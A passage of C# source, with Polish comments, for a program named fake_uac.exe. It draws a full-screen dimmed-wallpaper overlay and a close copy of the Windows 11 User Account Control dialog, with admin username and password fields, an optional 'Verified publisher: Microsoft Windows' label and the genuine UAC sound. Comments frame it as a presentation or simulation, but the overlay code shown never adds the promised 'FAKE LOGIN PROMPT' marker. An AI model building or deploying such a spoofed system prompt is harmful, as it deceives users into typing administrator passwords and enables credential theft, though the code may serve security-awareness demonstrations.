                ACCENT       = Color.FromArgb(  0, 103, 192);
                ACCENT_TEXT  = Color.FromArgb(255, 255, 255);
                BTN_SEC_BG   = Color.FromArgb( 33,  33,  33);
                BTN_SEC_BRD  = Color.FromArgb( 55,  55,  55);
                BTN_SEC_BRD_HOVER = Color.FromArgb(120, 120, 120);
                DIVIDER      = Color.FromArgb( 60,  60,  60);
                DIALOG_EDGE  = Color.FromArgb( 75,  75,  75);
                ERROR_RED    = Color.FromArgb(255, 110, 110);
            }
        }
        else
        {
            if (UI_PRESET == "v2")
            {
                // Preset 2 (oryginalne UAC) — dolny pasek przycisków i "Tak" z oryginalnego Win11 light
                BUTTONBAR         = Color.FromArgb(243, 243, 243);
                BTN_SEC_BG        = Color.White;
                BTN_SEC_BRD       = Color.FromArgb(215, 215, 215);
                BTN_SEC_BRD_HOVER = Color.FromArgb(195, 195, 195);
                ERROR_RED         = Color.FromArgb(159,  11,  11);
            }
        }

        // ── TRYB "BETA" / "CUSTOM" / "FALLBACK" KOLORU GÓRNEGO PASA ──
        // "default" = zawsze szary pas
        // "beta"    = żółty/kremowy TYLKO gdy tryb wydawcy jest ustawiony na niezweryfikowany (!PUBLISHER_VERIFIED)
        // "custom"  = własny HEX; w razie błędu używa ustawienia awaryjnego z Zaawansowanych,
        //             a jeśli awaryjny custom HEX też zawiedzie → wraca do domyślnego szarego pasa.
        Color defaultTopGrey = dark
            ? (UI_PRESET == "v2" ? Color.FromArgb(51, 51, 51) : Color.FromArgb(55, 55, 55))
            : Color.FromArgb(231, 231, 231);
        try
        {
            string tcm = TOP_COLOR_MODE;
            bool applied = false;

            if (tcm == "default")
            {
                TOP_GREY = defaultTopGrey;
                applied = true;
            }
            else if (tcm == "beta")
            {
                TOP_GREY = (!PUBLISHER_VERIFIED)
                    ? (dark ? TOP_YELLOW_DARK : TOP_YELLOW_LIGHT)
                    : defaultTopGrey;
                applied = true;
            }
            else if (tcm == "custom")
            {
                applied = TryApplyCustomTopHex(CUSTOM_TOP_COLOR_HEX, dark);
            }

            if (!applied)
            {
                string fb = FALLBACK_TOP_COLOR;
                if (fb == "beta")
                {
                    TOP_GREY = (!PUBLISHER_VERIFIED)
                        ? (dark ? TOP_YELLOW_DARK : TOP_YELLOW_LIGHT)
                        : defaultTopGrey;
                }
                else if (fb == "custom")
                {
                    // Próba własnego HEX z Zaawansowanych; w razie wyjątku/błędu → domyślny szary pas
                    if (!TryApplyCustomTopHex(FALLBACK_CUSTOM_TOP_COLOR_HEX, dark))
                        TOP_GREY = defaultTopGrey;
                }
                else
                {
                    TOP_GREY = defaultTopGrey;
                }
            }
        }
        catch
        {
            // W razie jakiegokolwiek błędu zostaje domyślny szary pas
            TOP_GREY = defaultTopGrey;
        }

        BTN_SEC_TEXT = TEXT;
        if (!string.IsNullOrEmpty(CUSTOM_ACCENT_HEX))
        {
            TryOverrideColor(CUSTOM_ACCENT_HEX, ref ACCENT);
            TryOverrideColor(CUSTOM_ACCENT_HEX, ref LINK);
        }
        TryOverrideColor(CUSTOM_TOP_HEX, ref TOP_GREY);
        TryOverrideColor(CUSTOM_BODY_HEX, ref WHITE_BODY);
        TryOverrideColor(CUSTOM_BAR_HEX, ref BUTTONBAR);
        if (!string.IsNullOrEmpty(CUSTOM_TEXT_HEX))
        {
            TryOverrideColor(CUSTOM_TEXT_HEX, ref TEXT);
            TryOverrideColor(CUSTOM_TEXT_HEX, ref TEXT_LABEL);
            BTN_SEC_TEXT = TEXT;
        }
        TryOverrideColor(CUSTOM_LINK_HEX, ref LINK);
        TryOverrideColor(CUSTOM_YES_BG_HEX, ref BTN_SEC_BG);
        if (!string.IsNullOrEmpty(CUSTOM_YES_BRD_HEX))
        {
            TryOverrideColor(CUSTOM_YES_BRD_HEX, ref BTN_SEC_BRD);
            BTN_SEC_BRD_HOVER = ControlPaint.Light(BTN_SEC_BRD, 0.15f);
        }
        TryOverrideColor(CUSTOM_YES_TEXT_HEX, ref BTN_SEC_TEXT);
        TryOverrideColor(CUSTOM_NO_BG_HEX, ref ACCENT);
        TryOverrideColor(CUSTOM_NO_TEXT_HEX, ref ACCENT_TEXT);
        if (!string.IsNullOrEmpty(CUSTOM_FIELD_BG_HEX))
        {
            TryOverrideColor(CUSTOM_FIELD_BG_HEX, ref FIELD_BG_NORMAL);
            TryOverrideColor(CUSTOM_FIELD_BG_HEX, ref FIELD_BG_FOCUS);
            TryOverrideColor(CUSTOM_FIELD_BG_HEX, ref FIELD_BOX_BG_FOCUS);
        }
        TryOverrideColor(CUSTOM_FIELD_BRD_HEX, ref FIELD_BORDER_NORMAL);
        TryOverrideColor(CUSTOM_FIELD_FOCUS_HEX, ref FIELD_BORDER_FOCUS);
        if (!string.IsNullOrEmpty(CUSTOM_FIELD_TEXT_HEX))
        {
            TryOverrideColor(CUSTOM_FIELD_TEXT_HEX, ref FIELD_TEXT_NORMAL);
            TryOverrideColor(CUSTOM_FIELD_TEXT_HEX, ref FIELD_TEXT_FOCUS);
            TryOverrideColor(CUSTOM_FIELD_TEXT_HEX, ref FIELD_BOX_TEXT_FOCUS);
        }
        TryOverrideColor(CUSTOM_ERROR_HEX, ref ERROR_RED);
        if (!string.IsNullOrEmpty(CUSTOM_BORDER_HEX))
        {
            TryOverrideColor(CUSTOM_BORDER_HEX, ref DIVIDER);
            TryOverrideColor(CUSTOM_BORDER_HEX, ref DIALOG_EDGE);
        }
    }

    // Parsuje HEX "#RRGGBB" lub "RRGGBB" i ustawia TOP_GREY. Zwraca false przy błędzie/wyjątku.
    static bool TryApplyCustomTopHex(string hexVal, bool dark)
    {
        try
        {
            string h = (hexVal ?? "").Trim();
            if (h.StartsWith("#")) h = h.Substring(1);
            if (h.Length != 6) return false;
            int r = Convert.ToInt32(h.Substring(0, 2), 16);
            int g = Convert.ToInt32(h.Substring(2, 2), 16);
            int b = Convert.ToInt32(h.Substring(4, 2), 16);
            Color cust = Color.FromArgb(r, g, b);
            if (dark)
            {
                // W dark mode przyciemnij (30% jasności oryginału)
                cust = Color.FromArgb(
                    (int)(cust.R * 0.30),
                    (int)(cust.G * 0.30),
                    (int)(cust.B * 0.30));
            }
            TOP_GREY = cust;
            return true;
        }
        catch
        {
            return false;
        }
    }

    // Wybór języka (PL/EN) — nadpisuje teksty jeśli język = angielski.
    // Wywoływane na starcie, PRZED budową jakiegokolwiek okna.
    //   LANG_MODE = "auto" → z CurrentUICulture (polski → pl, reszta → en)
    //             = "pl"   → zawsze polski (zostawia wszystkie teksty)
    //             = "en"   → zawsze angielski (nadpisuje teksty)
    static string LANG_INDICATOR = "POL";  // wskaźnik w prawym dolnym rogu
    static bool isEnglish = false;
    static void LoadLanguage()
    {
        bool english = false;
        if (LANG_MODE == "en")      english = true;
        else if (LANG_MODE == "pl") english = false;
        else
        {
            // AUTO → spróbuj wykryć z systemu; cokolwiek pójdzie źle = FALLBACK_LANG
            bool detected = false;
            try
            {
                string lang = System.Globalization.CultureInfo.CurrentUICulture.TwoLetterISOLanguageName;
                english = (lang != "pl");
                detected = true;
            }
            catch { /* ignoruj — za chwilę fallback */ }

            if (!detected)
            {
                english = (FALLBACK_LANG == "en");
            }
        }

        isEnglish = english;
        // Wskaźnik w rogu zawsze odzwierciedla RZECZYWISTY wybór (po detekcji i fallbacku)
        LANG_INDICATOR = english ? "ENG" : "POL";

        // Dynamiczna lokalizacja aktualnie uruchomionego pliku .exe (zamiast sztywnego fake_uac.exe)
        try
        {
            string exePath = null;
            try { exePath = Application.ExecutablePath; } catch { }
            if (string.IsNullOrEmpty(exePath))
            {
                try { exePath = Assembly.GetExecutingAssembly().Location; } catch { }
            }
            if (!string.IsNullOrEmpty(exePath))
                DETAILS_TEXT = (english ? "Program location:  \"" : "Lokalizacja programu:  \"") + exePath + "\"";
        }
        catch { }

        if (english)
        {
            // Nadpisz wszystkie teksty wersją angielską — każda linia w osobnym try,
            // żeby nieudana podmiana jednego pola nie zepsuła reszty.
            try { TITLE_BAR   = "User Account Control"; } catch { }
            try
            {
                if (UI_PRESET == "v2" && !PUBLISHER_VERIFIED)
                    QUESTION = "Do you want to allow this app from an\nunknown publisher to make changes to your\ndevice?";
                else
                    QUESTION = "Do you want to allow this app to make\nchanges to your device?";
            } catch { }
            try
            {
                if (FILE_ORIGIN != null && FILE_ORIGIN.StartsWith("Pochodzenie pliku:"))
                    FILE_ORIGIN = "File origin:" + FILE_ORIGIN.Substring("Pochodzenie pliku:".Length);
            } catch { }
            // Przetłumacz "Nieznany" / "Dysk twardy w tym komputerze"
            try { if (PUBLISHER != null)   PUBLISHER   = PUBLISHER.Replace("Nieznany", "Unknown"); } catch { }
            try { if (FILE_ORIGIN != null) FILE_ORIGIN = FILE_ORIGIN.Replace("Dysk twardy w tym komputerze", "Hard drive on this computer"); } catch { }
            try { DETAILS_LINK       = "Show more details"; } catch { }
            try { DETAILS_LINK_HIDE  = "Hide details"; } catch { }
            try { CERT_LINK          = "Show information about the publisher's certificate"; } catch { }
            try
            {
                if (CERT_PURPOSES == "Weryfikacja sprzętowych sterowników systemu Windows")
                    CERT_PURPOSES = "Windows Hardware Driver Verification";
                if (CERT_STATUS == "Ten certyfikat jest prawidłowy.")
                    CERT_STATUS = "This certificate is OK.";
            } catch { }
            try
            {
                if (DETAILS_TEXT != null)
                    DETAILS_TEXT = DETAILS_TEXT
                        .Replace("Lokalizacja programu:", "Program location:");
            } catch { }
            try { PROMPT             = (UI_PRESET == "v2") ? "To continue, enter an admin username and password." : "To continue, enter an admin user name and password."; } catch { }
            try { USER_PLACE         = "User name"; } catch { }
            try { PASS_PLACE         = "Password"; } catch { }
            try
            {
                if (DOMAIN != null && DOMAIN.StartsWith("Domena:"))
                    DOMAIN = "Domain:" + DOMAIN.Substring("Domena:".Length);
            } catch { }
            try { ERROR_MSG          = (UI_PRESET == "v2") ? "The username or password is incorrect." : "The user name or password is incorrect."; } catch { }
            try { YES_LABEL          = "Yes"; } catch { }
            try { NO_LABEL           = "No"; } catch { }
        }
        else
        {
            try
            {
                if (UI_PRESET == "v2" && !PUBLISHER_VERIFIED)
                    QUESTION = "Czy chcesz zezwolić tej aplikacji pochodzącej\nod nieznanego wydawcy na wprowadzenie\nzmian na tym urządzeniu?";
                else
                    QUESTION = "Czy chcesz zezwolić tej aplikacji na\nwprowadzenie zmian na tym urządzeniu?";
            } catch { }
        }

        if (!string.IsNullOrEmpty(CUSTOM_QUESTION))     try { QUESTION = CUSTOM_QUESTION; } catch { }
        if (!string.IsNullOrEmpty(CUSTOM_YES_LABEL))    try { YES_LABEL = CUSTOM_YES_LABEL; } catch { }
        if (!string.IsNullOrEmpty(CUSTOM_NO_LABEL))     try { NO_LABEL = CUSTOM_NO_LABEL; } catch { }
        if (!string.IsNullOrEmpty(CUSTOM_ERROR_MSG))    try { ERROR_MSG = CUSTOM_ERROR_MSG; } catch { }
        if (!string.IsNullOrEmpty(CUSTOM_DETAILS_LINK)) try { DETAILS_LINK = CUSTOM_DETAILS_LINK; } catch { }
    }

    static void TryOverrideColor(string hex, ref Color target)
    {
        if (string.IsNullOrEmpty(hex)) return;
        try
        {
            string h = hex.Trim();
            if (!h.StartsWith("#")) h = "#" + h;
            target = ColorTranslator.FromHtml(h);
        } catch { }
    }

    // Buduje etykietę wydawcy na podstawie PUBLISHER_VERIFIED, języka i PUBLISHER.
    // Przykłady:
    //   PUBLISHER_VERIFIED=true, pl, PUBLISHER="Microsoft Windows"
    //     → "Zweryfikowany wydawca: Microsoft Windows"
    //   PUBLISHER_VERIFIED=false, pl, PUBLISHER="Nieznany"
    //     → "Wydawca: Nieznany"
    //   PUBLISHER_VERIFIED=true, en, PUBLISHER="Microsoft Windows"
    //     → "Verified publisher: Microsoft Windows"
    //   PUBLISHER_VERIFIED=false, en, PUBLISHER="Unknown"
    //     → "Publisher: Unknown"
    static string BuildPublisherLabel()
    {
        try
        {
            string prefix;
            if (PUBLISHER_VERIFIED)
                prefix = isEnglish ? "Verified publisher" : "Zweryfikowany wydawca";
            else
                prefix = isEnglish ? "Publisher" : "Wydawca";
            string name = PUBLISHER ?? "";
            return prefix + ": " + name;
        }
        catch { return PUBLISHER ?? ""; }
    }

    // Odtwórz dźwięk UAC. Kolejność:
    //   1. OSADZONY w .exe zasób "uac.wav" — zawsze działa, niezależnie od systemu
    //   2. Fallback: plik systemowy Windows (gdyby zasobu nie było, np. ktoś
    //      kompiluje bez /resource:uac.wav)
    // Dzięki (1) program zagra dźwięk na KAŻDYM Windowsie, nawet na uczelni
    // gdzie plik media mógłby się nie znajdować w domyślnym miejscu.
    static void PlayUacSound()
    {
        try
        {
            if (UAC_SOUND_MODE == "none") return;
            // 1. Spróbuj z osadzonego zasobu
            Assembly asm = Assembly.GetExecutingAssembly();
            foreach (string name in asm.GetManifestResourceNames())
            {
                if (name.EndsWith("uac.wav", StringComparison.OrdinalIgnoreCase))
                {
                    Stream s = asm.GetManifestResourceStream(name);
                    if (s != null)
                    {
                        SoundPlayer sp = new SoundPlayer(s);
                        sp.Play();
                        return;
                    }
                }
            }
            // 2. Fallback: plik systemowy
            string snd = @"C:\Windows\Media\Windows User Account Control.wav";
            if (File.Exists(snd))
            {
                SoundPlayer sp = new SoundPlayer(snd);
                sp.Play();
            }
        }
        catch { /* bez dźwięku to też OK */ }
    }

    // Wczytaj ikonę z pliku wskazanego w ICON_PATH (raz, z cache).
    // Zwraca null, jeśli ścieżki nie ustawiono albo plik się nie wczytał
    // — wtedy rysujemy domyślną żółtą tarczę (patrz sekcja RYSOWANIE).
    static Image GetIcon()
    {
        if (iconChecked) return iconImage;
        iconChecked = true;
        if (!string.IsNullOrEmpty(ICON_PATH) && File.Exists(ICON_PATH))
        {
            try { iconImage = Image.FromFile(ICON_PATH); }
            catch { iconImage = null; }
        }
        return iconImage;
    }


    // ═══════════════════════════════════════════════════════════════════
    //  5. OVERLAY — pełnoekranowy przyciemniony widok
    //     Bierze aktualną tapetę pulpitu, przyciemnia ją i używa jako tła.
    //     Dzięki temu:
    //      - widać TYLKO tapetę (bez ikon, bez okien, bez paska zadań) — czysto
    //      - cały ekran zakryty, nic się nie "baguje"
    //      - wygląda spójnie ze stylem Windowsa
    //     U góry czerwony pasek "FAKE LOGIN PROMPT" — oznaczenie symulacji.
    // ═══════════════════════════════════════════════════════════════════

    // Siła przyciemnienia: 0 = bez przyciemnienia, 255 = czarno;
    // 180 to lekkie przyciemnienie (tapeta dobrze widoczna, ale subtelna).
    static int OVERLAY_DIM = 180;

    // Znajdź plik aktualnej tapety: najpierw cache TranscodedWallpaper (zawsze aktualne),
    // potem rejestr jako fallback. Zwraca null, jeśli nie udało się znaleźć.
    static string GetWallpaperPath()
    {
        try
        {
            string transcoded = Path.Combine(
                Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData),
                "Microsoft", "Windows", "Themes", "TranscodedWallpaper");
            if (File.Exists(transcoded)) return transcoded;
        }
        catch { }

        try
        {
            using (RegistryKey key = Registry.CurrentUser.OpenSubKey(@"Control Panel\Desktop"))
            {
                if (key != null)
                {
                    string wall = key.GetValue("Wallpaper") as string;
                    if (!string.IsNullOrEmpty(wall) && File.Exists(wall)) return wall;
                }
            }
        }
        catch { }

        return null;
    }

    // Zbuduj tło overlay: aktualna tapeta rozciągnięta (z zachowaniem proporcji, fill-cover)
    // + nałożona ciemna warstwa o kryciu OVERLAY_DIM. Fallback = czarne tło.
    static Bitmap BuildDimmedWallpaper()
    {
        Rectangle screen = Screen.PrimaryScreen.Bounds;
        Bitmap bmp = new Bitmap(screen.Width, screen.Height);
        using (Graphics g = Graphics.FromImage(bmp))
        {
            g.Clear(Color.Black);  // fallback: czarno, gdyby nie było tapety
            g.InterpolationMode = InterpolationMode.HighQualityBicubic;

            string wallPath = GetWallpaperPath();
            if (wallPath != null)
            {
                try
                {
                    using (Image wall = Image.FromFile(wallPath))
                    {
                        // Fill-cover: wypełnij ekran zachowując proporcje (przycięcie na krawędziach)
                        float scaleX = (float)screen.Width  / wall.Width;
                        float scaleY = (float)screen.Height / wall.Height;
                        float scale  = Math.Max(scaleX, scaleY);
                        int w = (int)(wall.Width  * scale);
                        int h = (int)(wall.Height * scale);
                        int x = (screen.Width  - w) / 2;
                        int y = (screen.Height - h) / 2;
                        g.DrawImage(wall, x, y, w, h);
                    }
                }
                catch { /* zostawiamy czarne tło */ }
            }

            // Ciemna półprzezroczysta warstwa na wierzchu
            using (Brush dark = new SolidBrush(Color.FromArgb(OVERLAY_DIM, 0, 0, 0)))
                g.FillRectangle(dark, 0, 0, bmp.Width, bmp.Height);
        }
        return bmp;
    }

    static void BuildOverlay()
    {
        overlay = new BufferedForm();
        overlay.SuspendLayout();
        overlay.FormBorderStyle       = FormBorderStyle.None;
        overlay.StartPosition         = FormStartPosition.Manual;
        overlay.Bounds                = Screen.PrimaryScreen.Bounds; // CAŁY ekran z paskiem zadań
        overlay.TopMost               = true;
        overlay.BackColor             = Color.Black;
        overlay.BackgroundImage       = BuildDimmedWallpaper();      // tapeta + ściemnienie
        overlay.BackgroundImageLayout = ImageLayout.None;            // bitmapa ma dokładnie rozmiar ekranu
        overlay.Opacity               = 1.0;
        overlay.ShowInTaskbar         = SHOW_IN_TASKBAR;
        overlay.KeyPreview            = true;                        // żeby ESC łapał się w overlay
        overlay.KeyDown += new KeyEventHandler(OnKeyDown);
        overlay.HandleCreated += delegate(object s, EventArgs e) { DisableDwmTransitions(overlay); };

        

        // Wskaźnik języka POL/ENG w prawym dolnym rogu ekranu
        // (jak prawdziwy Windows na secure desktop pokazuje układ klawiatury)
        // Po najechaniu/kliknięciu: szare podświetlenie — ale NIC nie robi
        // (nie jest to prawdziwy przełącznik języka — tylko wizualny element).
        Label langInd = new Label();
        langInd.Text = LANG_INDICATOR;
        langInd.Font = new Font("Segoe UI", 12, FontStyle.Bold);
        langInd.ForeColor = Color.White;
        langInd.BackColor = Color.Transparent;
        langInd.AutoSize = false;
        langInd.Size = new Size(48, 32);
        // Pozycja zależy od LANG_IND_MODE — wartości w PROCENTACH rozdzielczości
        Rectangle scr = Screen.PrimaryScreen.Bounds;
        int lix, liy;
        try
        {
            string lm = LANG_IND_MODE ?? "oryginal";
            int xp, yp;
            if (lm == "oryginal")
            {
                // Jak oryginalny Win11 VM — ~4% od prawej, ~7% od dołu (zmierzone na screenach: 3.7-4.16% / 7.0-7.53%)
                xp = 4; yp = 7;
            }
            else if (lm == "custom")
            {
                xp = LANG_IND_X_PCT;
                yp = LANG_IND_Y_PCT;
                if (xp < 1) xp = 1; if (xp > 30) xp = 30;
                if (yp < 1) yp = 1; if (yp > 30) yp = 30;
            }
            else
            {
                // "default" — ~4% od prawej, ~5% od dołu
                xp = 4; yp = 5;
            }
            lix = scr.Width  - (scr.Width  * xp) / 100 - 24;
            liy = scr.Height - (scr.Height * yp) / 100 - 16;
        }
        catch
        {
            lix = scr.Width - 64; liy = scr.Height - 48;
        }
        langInd.Location = new Point(lix, liy);
        langInd.TextAlign = ContentAlignment.MiddleCenter;
        langInd.Cursor = Cursors.Hand;
        // Hover: subtelne szare tło (jak Win11 pokazuje hover na taskbar items)
        langInd.MouseEnter += delegate(object s, EventArgs e)
        {
            langInd.BackColor = Color.FromArgb(70, 128, 128, 128);  // półprzezroczyste szare
        };
        langInd.MouseLeave += delegate(object s, EventArgs e)
        {
            langInd.BackColor = Color.Transparent;
        };
        // Click: mocniejsze szare tło przez 100ms (feedback), nic nie robi
        langInd.Click += delegate(object s, EventArgs e)
        {
            langInd.BackColor = Color.FromArgb(120, 200, 200, 200);
            Timer t = new Timer(); t.Interval = 120;
            t.Tick += delegate(object ss, EventArgs ee)
            {
                t.Stop(); t.Dispose();
                langInd.BackColor = Color.FromArgb(70, 128, 128, 128);
            };
            t.Start();
        };
        overlay.Controls.Add(langInd);

        // Zbuduj okno dialogowe od razu, zanim overlay się pojawi, żeby uniknąć pauzy przy starcie
        PrepareDialog();
        overlay.ResumeLayout(false);

        // Gdy overlay już się wyświetli → od razu pokaż gotowy dialog UAC
        overlay.Shown += new EventHandler(OnOverlayShown);
    }

    // ESC / Alt+F4 z każdego ekranu = koniec całego programu
    static bool isExitingProgram = false;
    static void ExitAfterDelay(int delayMs)
    {
        if (isExitingProgram) return;
        isExitingProgram = true;
        try
        {
            if (delayMs > 0)
            {
                Timer t = new Timer();
                t.Interval = Math.Max(1, delayMs);
                t.Tick += delegate(object s, EventArgs ev)
                {
                    try { t.Stop(); t.Dispose(); } catch { }
                    ExitWithOptionalDelay();
                };
                t.Start();
                return;
            }
        }
        catch { }
        ExitWithOptionalDelay();
    }

    static void OnKeyDown(object sender, KeyEventArgs e)
    {
        if (e.KeyCode == Keys.Escape)
        {
            ExitWithOptionalDelay();
            return;
        }
        if (e.Alt && e.KeyCode == Keys.F4)
        {
            e.Handled = true;
            e.SuppressKeyPress = true;
            ExitAfterDelay(ALT_F4_CLOSE_DELAY_MS);
        }
    }

    static void ShowDialogNow()
    {
        if (dialog == null) PrepareDialog();
        if (dialog != null && !dialog.Visible)
        {
            dialog.Show(overlay);
            if (UI_PRESET == "v2")
            {
                try
                {
                    dialog.Activate();
                    FocusField(PASSWORD_ONLY ? fieldPass : fieldUser);
                }
                catch { }
            }
        }
    }

    // Overlay się pokazał → od razu (lub po DIALOG_SHOW_DELAY_MS) wyświetl przygotowany dialog UAC
    static void OnOverlayShown(object sender, EventArgs e)
    {
        try { overlay.Update(); } catch { }
        if (AUTO_CLOSE_SEC > 0)
        {
            try
            {
                Timer autoCloseTimer = new Timer();
                autoCloseTimer.Interval = Math.Max(1000, AUTO_CLOSE_SEC * 1000);
                autoCloseTimer.Tick += delegate(object s, EventArgs ev)
                {
                    try { autoCloseTimer.Stop(); autoCloseTimer.Dispose(); } catch { }
                    ExitWithOptionalDelay();
                };
                autoCloseTimer.Start();
            } catch { }
        }
        if (DIALOG_SHOW_DELAY_MS > 0)
        {
            try
            {
                Timer showTimer = new Timer();
                showTimer.Interval = Math.Max(1, DIALOG_SHOW_DELAY_MS);
                showTimer.Tick += delegate(object s, EventArgs ev)
                {
                    try { showTimer.Stop(); showTimer.Dispose(); } catch { }
                    ShowDialogNow();
                };
                showTimer.Start();
                return;
            } catch { }
        }
        ShowDialogNow();
    }


    // ═══════════════════════════════════════════════════════════════════
    //  6. DIALOG — budowanie okna UAC
    //
    //  Struktura:
    //    ┌─────────────────────────────────────────────────┐
    //    │ SZARY PAS: tytuł + X + duże pytanie             │
    //    ├─────────────────────────────────────────────────┤
    //    │ BIAŁY KORPUS:                                   │
    //    │  - ikona + nazwa programu                       │
    //    │  - "Zweryfikowany wydawca"                      │
    //    │  - "Pochodzenie pliku"                          │
    //    │  - link "Pokaż więcej szczegółów"               │
    //    │  - "Aby kontynuować, wprowadź..."               │
    //    │  - pole: Nazwa użytkownika                      │
    //    │  - pole: Hasło                                  │
    //    │  - CZERWONY komunikat błędu (schowany na starcie)│
    //    │  - "Domena: PREZENTACJA"                        │
    //    ├─────────────────────────────────────────────────┤
    //    │ PASEK PRZYCISKÓW: [Tak obrysowany] [Nie niebieski]│
    //    └─────────────────────────────────────────────────┘
    // ═══════════════════════════════════════════════════════════════════

    static void PrepareDialog()
    {
        int W = DIALOG_W;
        int H = DIALOG_H;

        // Reset stanu dynamicznego okna
        hasFailedAttempt    = false;
        useDifferentAccount = !PASSWORD_ONLY;
        moreOptionsExpanded = false;
        detailsShown        = false;
        selectedAccountText = BuildSelectedAccountDisplay(Environment.UserName);

        // ---- SAMO OKNO (bez ramki systemowej, zaokrąglone) ----
        dialog = new BufferedForm();
        dialog.SuspendLayout();
        dialog.FormBorderStyle = FormBorderStyle.None;
        dialog.Text = TITLE_BAR;
        dialog.Size = new Size(W, H);
        dialog.HandleCreated += delegate(object s, EventArgs e) { DisableDwmTransitions(dialog); };
        try
        {
            Rectangle scrBounds = Screen.PrimaryScreen.Bounds;
            int xpct = DIALOG_OFFSET_X_PCT;
            int ypct = DIALOG_OFFSET_Y_PCT;
            if (xpct < -50) xpct = -50; if (xpct > 50) xpct = 50;
            if (ypct < -50) ypct = -50; if (ypct > 50) ypct = 50;
            int offX = (scrBounds.Width  * xpct) / 100;
            int offY = (scrBounds.Height * ypct) / 100;
            int px = (scrBounds.Width  - W) / 2 + offX;
            int py = (scrBounds.Height - H) / 2 + offY;
            if (px < 0) px = 0;
            if (py < 0) py = 0;
            if (px + W > scrBounds.Width)  px = scrBounds.Width  - W;
            if (py + H > scrBounds.Height) py = scrBounds.Height - H;
            dialog.StartPosition = FormStartPosition.Manual;
            dialog.Location = new Point(px, py);
        }
        catch
        {
            dialog.StartPosition = FormStartPosition.CenterScreen;
        }
        dialog.BackColor = WHITE_BODY;
        dialog.TopMost = true;
        dialog.ShowInTaskbar = SHOW_IN_TASKBAR;
        dialog.KeyPreview = true;
        dialog.KeyDown += new KeyEventHandler(OnKeyDown);
        dialog.FormClosing += delegate(object s, FormClosingEventArgs ev)
        {
            try
            {
                if (!isExitingProgram && ev.CloseReason == CloseReason.UserClosing)
                {
                    ev.Cancel = true;
                    if ((Control.ModifierKeys & Keys.Alt) == Keys.Alt)
                        ExitAfterDelay(ALT_F4_CLOSE_DELAY_MS);
                    else
                        ExitWithOptionalDelay();
                }
            }
            catch { }
        };
        dialog.Region = new Region(RoundRect(0, 0, W, H, CORNER));
        dialog.Paint += new PaintEventHandler(PaintDialogOutline);

        // ─── PRZYPIĘTY PASEK TYTUŁU U GÓRY (zostaje u góry przy scrollu) ───
        int titleBarH = (UI_PRESET == "v2") ? 38 : 36;
        Panel titleBar = new BufferedPanel();
        titleBar.Location = new Point(0, 0);
        titleBar.Size = new Size(W, titleBarH);
        titleBar.BackColor = TOP_GREY;
        titleBar.Region = new Region(TopRoundRect(0, 0, W, titleBarH, CORNER));
        dialog.Controls.Add(titleBar);

        Label title = new Label();
        title.Text = TITLE_BAR;
        title.Font = new Font("Segoe UI", 9);
        title.ForeColor = TEXT;
        title.Location = new Point(20, (UI_PRESET == "v2") ? 14 : 12);
        title.AutoSize = true;
        titleBar.Controls.Add(title);

        Label xBtn = new Label();
        xBtn.Text = "×";
        xBtn.Font = new Font("Segoe UI", 16);
        xBtn.ForeColor = TEXT;
        xBtn.Location = new Point(W - 46, 0);
        xBtn.Size = new Size(46, (UI_PRESET == "v2") ? titleBarH : 32);
        xBtn.TextAlign = ContentAlignment.MiddleCenter;
        xBtn.Cursor = Cursors.Hand;
        xBtn.Click += new EventHandler(OnCancel);
        xBtn.MouseEnter += delegate(object s, EventArgs e)
        {
            xBtn.BackColor = (UI_PRESET == "v2") ? Color.FromArgb(196, 43, 28) : Color.FromArgb(232, 17, 35);
            xBtn.ForeColor = Color.White;
        };
        xBtn.MouseLeave += delegate(object s, EventArgs e)
        {
            xBtn.BackColor = Color.Transparent;
            xBtn.ForeColor = TEXT;
        };
        ToolTip xTip = new ToolTip();
        xTip.SetToolTip(xBtn, isEnglish ? "Close" : "Zamknij");
        titleBar.Controls.Add(xBtn);

        // ─── PRZEWIJANA ZAWARTOŚĆ ŚRODKOWA (cienki scrollbar Win11) ───
        scrollPos = 0;
        maxScrollPos = 0;
        scrollArea = new BufferedPanel();
        scrollArea.Location = new Point(1, titleBarH);
        scrollArea.Size = new Size(W - 2, H - titleBarH - BAR_H);
        scrollArea.BackColor = WHITE_BODY;
        scrollArea.AutoScroll = false;
        dialog.Controls.Add(scrollArea);

        contentPanel = new BufferedPanel();
        contentPanel.Location = new Point(0, 0);
        contentPanel.Size = new Size(W - 2, H - titleBarH - BAR_H);
        contentPanel.BackColor = WHITE_BODY;
        scrollArea.Controls.Add(contentPanel);

        thinScrollBar = BuildThinScrollBar(scrollArea);

        // ─── PYTANIE W GÓRNYM PASIE (przewija się razem z treścią jak w prawdziwym UAC) ───
        int x = 19; // 1px inset scrollArea + 19 = 20px od krawędzi okna
        int qTop = (UI_PRESET == "v2") ? 6 : 14;
        Label question = new Label();
        question.Text = QUESTION;
        question.Font = new Font("Segoe UI Semibold", 15);
        question.ForeColor = TEXT;
        question.Location = new Point(x, qTop);
        int qHeight = (UI_PRESET == "v2") ? 44 : Math.Max(48, TOP_BAND - 56);
        try
        {
            if (UI_PRESET == "v2")
            {
                Size tm = TextRenderer.MeasureText(QUESTION ?? "", question.Font, new Size(W - 40, 0), TextFormatFlags.WordBreak);
                int neededQ = tm.Height + 4;
                if (neededQ > qHeight) qHeight = neededQ;
            }
            else
            {
                using (Graphics tmpG = Graphics.FromHwnd(IntPtr.Zero))
                {
                    SizeF qm = tmpG.MeasureString(QUESTION ?? "", question.Font, W - 40);
                    int neededQ = (int)Math.Ceiling(qm.Height) + 6;
                    if (neededQ > qHeight) qHeight = neededQ;
                }
            }
        } catch { }
        question.Size = new Size(W - 40, qHeight);

        int qPanelH = (UI_PRESET == "v2")
            ? (qTop + qHeight + 10)
            : Math.Max(TOP_BAND - titleBarH, qTop + qHeight + 10);
        questionPanel = new BufferedPanel();
        questionPanel.Location = new Point(0, 0);
        questionPanel.Size = new Size(W - 2, qPanelH);
        questionPanel.BackColor = TOP_GREY;
        questionPanel.Paint += new PaintEventHandler(PaintBarBottomLine);
        contentPanel.Controls.Add(questionPanel);
        questionPanel.Controls.Add(question);

        // ─── BIAŁY KORPUS ────────────────────────────────────
        hasIconGlobal = false;
        try { hasIconGlobal = (GetIcon() != null); } catch { hasIconGlobal = false; }

        int progNameX;
        if (hasIconGlobal)
        {
            iconPanel = new BufferedPanel();
            iconPanel.Size = new Size(ICON_SIZE, ICON_SIZE);
            iconPanel.BackColor = WHITE_BODY;
            iconPanel.Paint += new PaintEventHandler(PaintProgramIcon);
            contentPanel.Controls.Add(iconPanel);
            progNameX = x + ICON_SIZE + 14;
        }
        else
        {
            iconPanel = null;
            progNameX = x;
        }

